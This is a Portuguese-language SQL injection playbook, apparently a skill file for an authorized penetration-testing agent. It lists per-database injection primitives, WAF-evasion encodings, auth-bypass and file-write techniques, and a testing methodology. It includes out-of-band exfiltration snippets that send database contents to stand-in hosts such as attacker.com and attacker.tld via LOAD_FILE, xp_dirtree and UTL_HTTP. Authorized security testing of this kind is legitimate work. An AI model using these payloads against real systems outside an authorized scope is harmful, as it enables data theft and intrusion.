---
name: sql-injection
description: Teste de injeção SQL cobrindo técnicas union, cega, baseada em erro e bypass de ORM
license: Apache-2.0
metadata:
  author: anubis
  category: exploit
  origin: strix-agents/vulnerabilities/sql_injection.md
---

# SQL Injection

> Uso autorizado apenas. Nada aqui se aplica fora do escopo/RoE carregado em
> ``anubis.guard``. Alvo fora de escopo = pare.

## Quando usar
Teste de injeção SQL cobrindo técnicas union, cega, baseada em erro e bypass de ORM

## Pré-requisitos / escopo
- Engajamento com escopo e autorização válidos (``anubis.guard.scope``); o alvo
  precisa estar in-scope antes de qualquer comando.
- Sandbox Kali ativo; proxy de evidência de pé quando houver tráfego HTTP.
- Perfil de ruído e budget definidos (``quiet``/``balanced``/``aggressive``).

## Procedimento
SQLi continua sendo uma das classes de vulnerabilidade mais duráveis e de maior impacto. A exploração moderna foca em diferenças de parser, bordas de ORM/query-builder, superfícies JSON/XML/CTE/JSONB, exfiltração out-of-band e canais cegos sutis. Trate toda concatenação de string em SQL como suspeita.

### Superfície de ataque

**Bancos**
- Relacionais clássicos: MySQL/MariaDB, PostgreSQL, MSSQL, Oracle
- Superfícies mais novas: operadores JSON/JSONB, full-text/search, geoespacial, window functions, CTEs, lateral joins

**Caminhos de integração**
- ORMs, query builders, procedures armazenadas
- servidores de busca, reporting/exporters

**Locais de input**
- Path/query/body/header/cookie
- encodings mistos (URL, JSON, XML, multipart)
- Identificador vs valor: nomes de tabela/coluna (exigem quoting/escaping) vs literais (requisitos de aspas/CAST)
- Query builders: `whereRaw`/`orderByRaw`, templates de string em ORMs
- coerção de JSON ou operadores de containment de array
- endpoints batch/bulk e geradores de relatório que embutem filtros diretamente

### Canais de detecção

**Baseado em erro**
- Provoque erros de tipo/constraint/parser que revelam stack/versão/caminhos

**Baseado em booleano**
- Pareie requests que diferem só na verdade do predicado
- Compare status/body/length/ETag

**Baseado em tempo**
- `SLEEP`/`pg_sleep`/`WAITFOR`
- Use gating com subselect para evitar ruído de latência global

**Out-of-band (OAST)**
- callbacks DNS/HTTP via primitivas específicas do DB

### Primitivas por DBMS

#### MySQL

- Versão/usuário/db: `@@version`, `database()`, `user()`, `current_user()`
- Baseado em erro: `extractvalue()`/`updatexml()` (antigos), funções JSON para moldar o erro
- File IO: `LOAD_FILE()`, `SELECT ... INTO DUMPFILE/OUTFILE` (exige privilégio FILE, secure_file_priv)
- OOB/DNS: `LOAD_FILE(CONCAT('\\\\',database(),'.attacker.com\\a'))`
- Time: `SLEEP(n)`, `BENCHMARK`
- JSON: `JSON_EXTRACT`/`JSON_SEARCH` com caminhos forjados; funções GIS às vezes vazam

#### PostgreSQL

- Versão/usuário/db: `version()`, `current_user`, `current_database()`
- Baseado em erro: levante exceção via casts não suportados ou divisão por zero; erros de `xpath()` no xml2
- OOB: `COPY (program ...)` ou dblink/foreign data wrappers (quando habilitados); extensões http
- Time: `pg_sleep(n)`
- Arquivos: `COPY table TO/FROM '/path'` (exige superuser), `lo_import`/`lo_export`
- JSON/JSONB: operadores `->`, `->>`, `@>`, `?|` com lateral/CTE para extração cega

#### MSSQL

- Versão/db/usuário: `@@version`, `db_name()`, `system_user`, `user_name()`
- OOB/DNS: `xp_dirtree`, `xp_fileexist`; HTTP via OLE automation (`sp_OACreate`) se habilitado
- Exec: `xp_cmdshell` (muitas vezes desabilitado), `OPENROWSET`/`OPENDATASOURCE`
- Time: `WAITFOR DELAY '0:0:5'`; funções pesadas causam delays mensuráveis
- Baseado em erro: convert/parse, divisão por zero, vazamentos via `FOR XML PATH`

#### Oracle

- Versão/db/usuário: banner de `v$version`, `ora_database_name`, `user`
- OOB: `UTL_HTTP`/`DBMS_LDAP`/`UTL_INADDR`/`HTTPURITYPE` (depende de permissões)
- Time: `dbms_lock.sleep(n)`
- Baseado em erro: conversões `to_number`/`to_date`, `XMLType`
- Arquivo: `UTL_FILE` com objetos de diretório (privilegiado)

### Vulnerabilidades-chave

#### Extração via UNION

- Determine a contagem e os tipos de coluna via `ORDER BY n` e `UNION SELECT null,...`
- Alinhe tipos com `CAST`/`CONVERT`; force para text/json para o render
- Quando UNION é filtrado, mude para canais baseados em erro ou cegos

#### Extração cega

- Ramifique em predicados de um bit usando `SUBSTRING`/`ASCII`, `LEFT`/`RIGHT` ou operadores JSON/array
- Busca binária no espaço de caracteres para menos requests
- Codifique as saídas (hex/base64) para normalizar
- Condicione delays dentro de subqueries para reduzir ruído: `AND (SELECT CASE WHEN (predicate) THEN pg_sleep(0.5) ELSE 0 END)`

#### Out-of-band

- Prefira OAST para minimizar ruído e contornar caminhos de resposta estritos
- Embute dados em labels DNS ou params de query HTTP
- MSSQL: `xp_dirtree \\\\<data>.attacker.tld\\a`
- Oracle: `UTL_HTTP.REQUEST('http://<data>.attacker')`
- MySQL: `LOAD_FILE` com caminho UNC

#### Primitivas de escrita

- Bypass de auth: injete tautologias baseadas em OR ou subselects nas checagens de login
- Mudança de privilégio: atualize role/plan/feature flags quando UPDATE é injetável
- File write: `INTO OUTFILE`/`DUMPFILE`, `COPY TO`, redirecionamento via `xp_cmdshell`
- Abuso de job/proc: agende tarefas ou crie procedures/functions quando as permissões permitem

#### ORMs e query builders

- APIs perigosas: `whereRaw`/`orderByRaw`, interpolação de string em cláusulas LIKE/IN/ORDER
- Injeções via quoting de identificador (nomes de tabela/coluna) quando input do usuário é interpolado em identificadores
- Operadores de containment JSON expostos por ORMs (ex.: `@>` no PostgreSQL) com fragmentos crus
- Mismatch de parâmetro: parametrização parcial onde operadores ou listas ficam sem bind (`IN (...)`)

#### Contextos incomuns

- ORDER BY/GROUP BY/HAVING com `CASE WHEN` para canais booleanos
- LIMIT/OFFSET: injete no OFFSET para produzir timing mensurável ou formato de página
- Helpers de full-text/search: `MATCH AGAINST`, `to_tsvector`/`to_tsquery` com mistura de payload
- Funções XML/JSON: geração de erro via documentos/caminhos malformados

### Técnicas de bypass

**Whitespace/espaçamento**
- `/**/`, `/**/!00000`, comentários, quebras de linha, tabs
- `0xe3 0x80 0x80` (espaço ideográfico)

**Divisão de palavra-chave**
- `UN/**/ION`, `U%4eION`, backticks/aspas, case folding

**Truques numéricos**
- Notação científica, signed/unsigned, hex (`0x61646d696e`)

**Encodings**
- URL encoding duplo, normalizações Unicode mistas (NFKC/NFD)
- `char()`/`CONCAT_ws` para montar tokens

**Relocação de cláusula**
- Subselects, derived tables, CTEs (`WITH`), lateral joins para esconder o formato do payload

### Metodologia de teste

1. **Identifique o formato da query** - SELECT/INSERT/UPDATE/DELETE, presença de WHERE/ORDER/GROUP/LIMIT/OFFSET
2. **Determine a influência do input** - input do usuário em identificadores vs valores
3. **Confirme a classe de injeção** - erros refletidos, diffs booleanos, timing ou callbacks out-of-band
4. **Escolha o oráculo mais discreto** - prefira baseado em erro ou booleano a um time-based barulhento
5. **Estabeleça o canal de extração** - UNION (se visível), baseado em erro, extração de bit booleana, time-based ou OAST/DNS
6. **Pivote para metadata** - versão, usuário atual, nome do banco
7. **Mire tabelas de alto valor** - bypass de auth, mudança de role, acesso a filesystem se viável

### Validação

1. Mostre um oráculo confiável (erro/booleano/tempo/OAST) e prove controle alternando os predicados
2. Extraia metadata verificável (versão, usuário atual, nome do banco) usando o canal estabelecido
3. Recupere ou modifique um alvo não trivial (linhas de tabela, flag de role) dentro do escopo legal
4. Entregue requests reproduzíveis que diferem só no fragmento injetado
5. Onde aplicável, demonstre bypass de defesa em profundidade (WAF ligado, ainda explorável via variante)

### Falsos positivos

- Erros genéricos sem relação com parsing SQL ou constraints
- Tamanhos de resposta estáticos por causa de templating, não da verdade do predicado
- Delays artificiais de rede/CPU sem relação com as chamadas de função injetadas
- Queries parametrizadas sem concatenação de string, verificadas por code review

### Impacto

- Exfiltração direta de dados e exposição de privacidade/regulatória
- Bypass de autenticação e autorização via predicados manipulados
- Acesso a arquivo server-side ou execução de comando (depende de plataforma/privilégio)
- Impacto persistente em supply chain via dados, jobs ou procedures modificados

### Dicas de operador

1. Escolha primeiro o oráculo confiável mais discreto; evite sleeps longos e barulhentos
2. Normalize as respostas (length/ETag/digest) para reduzir variância ao comparar
3. Mire metadata e pule direto para tabelas críticas de negócio; minimize ruído lateral
4. Quando UNION falha, mude para extração de bit baseada em erro ou cega; prefira OAST quando disponível
5. Trate ORMs como wrappers finos: fragmentos crus costumam passar; audite `whereRaw`/`orderByRaw`
6. Use CTEs/derived tables para contrabandear expressões quando filtros bloqueiam SELECT diretamente
7. Explore operadores JSON/JSONB no Postgres e funções JSON no MySQL para side channels
8. Mantenha payloads portáveis; mantenha dicionários específicos por DBMS para funções e tipos
9. Valide mitigações com testes negativos e code review; parametrize operadores/listas corretamente
10. Documente os formatos exatos de query; as defesas têm que casar com a forma como a query é construída, não com suposições

### Resumo

SQLi moderno vence onde a autorização e a construção de query se afastam das suposições. Faça bind de parâmetro em todo lugar, evite identificadores dinâmicos e valide na fronteira exata onde o input do usuário encontra o SQL.

## Evidência a capturar
- Requisição e resposta HTTP verbatim (par request/response do proxy),
- PoC mínimo executável e os passos exatos de reprodução,
- Resultado observado que prova o impacto (dado vazado, execução, bypass).

## Saída esperada
Findings verificados (status ``verified``/``reproducible``) com severidade, CVSS, classificação OWASP e evidência vinculada.
